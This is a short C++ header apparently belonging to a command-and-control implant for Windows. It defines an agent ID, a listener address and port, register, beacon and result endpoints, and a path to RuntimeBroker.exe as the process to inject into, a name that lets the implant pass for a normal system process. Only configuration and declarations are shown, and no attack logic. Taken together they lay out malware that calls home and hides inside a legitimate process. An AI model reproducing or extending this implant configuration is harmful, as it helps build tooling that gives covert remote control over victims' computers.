#pragma once
#include <windows.h>
#include <wininet.h>        
#include "crt/Mystring.h"
#include "crt/MyWstring.h"

#define AGENT_ID             "1ef17111-ac7d-422d-b59d-6c6a47358fd7"
#define LHOST                L"192.168.0.104"
#define LPORT                8443
#define REGISTER_ENDPOINT    L"/register"
#define BEACON_ENDPOINT      L"/beacon"
#define RESULT_ENDPOINT      L"/result"
#define INJECT_PATH          L"C:\\Windows\\System32\\RuntimeBroker.exe"

struct AgentConfig {
    MyString       AgentID;
    const wchar_t* HOST;
    INTERNET_PORT  PORT;
    const wchar_t* RegisterEndpoint;
    const wchar_t* BeaconLoopEndpoint;
    const wchar_t* ResultEndpoint;
    const wchar_t* pathToInject;
};

AgentConfig GetAgentConfig();